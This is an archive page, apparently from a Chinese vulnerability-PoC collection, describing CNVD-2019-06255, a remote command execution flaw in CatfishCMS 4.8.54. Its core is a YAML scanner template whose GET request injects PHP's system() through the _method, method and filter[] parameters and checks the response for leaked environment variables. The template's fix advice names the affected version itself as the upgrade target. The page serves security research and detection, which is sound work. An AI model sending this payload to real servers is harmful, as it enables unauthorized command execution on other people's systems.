---
title: 'CNVD-2019-06255: CatfishCMS RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CatfishCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2019/CNVD-2019-06255.yaml
biupoc_url: https://poc.biu.life/ti/Ct5RdbbCs6KHsOd-TcOwTArSyiNSl13g7WCZ3gomMixiXcBYgzfQtAtrI9DJjRtTkVGYd4DYYA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-06255.yaml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/CatfishCMS/%EF%BC%88CNVD-2019-06255%EF%BC%89CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C/
- https://s4e.io/tools/catfishcms-remote-code-execution-cnvd-2019-06255
- https://github.com/ping-0day/templates/blob/main/CNVD-2019-06255.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2019-06255.yaml
- https://www.i-monero.com/down/www.0-sec.org/0day/CatfishCMS/CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.html
---

# CNVD-2019-06255: CatfishCMS RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ct5RdbbCs6KHsOd-TcOwTArSyiNSl13g7WCZ3gomMixiXcBYgzfQtAtrI9DJjRtTkVGYd4DYYA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CatfishCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CatfishCMS 4.8.54 contains a remote command execution vulnerability in the "method" parameter.

## PoC

```yaml
id: CNVD-2019-06255

info:
  name: CatfishCMS RCE
  author: Lark-Lab
  severity: critical
  verified: false
  description: CatfishCMS 4.8.54 contains a remote command execution vulnerability in the "method" parameter.
  reference:
    - https://its401.com/article/yun2diao/91344725
    - https://github.com/xwlrbh/Catfish/issues/4
  solutions: Upgrade to CatfishCMS version 4.8.54 or later.
  tags: rce,cnvd,catfishcms,cnvd2019
  created: 2020/09/11

rules:
  r0:
    request:
      method: GET
      path: /s=set&_method=__construct&method=*&filter[]=system
    expression: |
      response.status == 200 &&
      response.body.bcontains(b'OS') &&
      response.body.bcontains(b'PATH') &&
      response.body.bcontains(b'SHELL') &&
      response.body.bcontains(b'USER')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2019-06255-catfishcms-rce.yaml`](../../pocs/2025/2025_cnvd-2019-06255-catfishcms-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2019/CNVD-2019-06255.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2019/CNVD-2019-06255.yaml
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/CatfishCMS/%EF%BC%88CNVD-2019-06255%EF%BC%89CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C/
- https://s4e.io/tools/catfishcms-remote-code-execution-cnvd-2019-06255
- https://github.com/ping-0day/templates/blob/main/CNVD-2019-06255.yaml
- https://github.com/KeepHowling/all_freaking_nuclei_templates/blob/main/CNVD-2019-06255.yaml
- https://www.i-monero.com/down/www.0-sec.org/0day/CatfishCMS/CatfishCMS%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.html
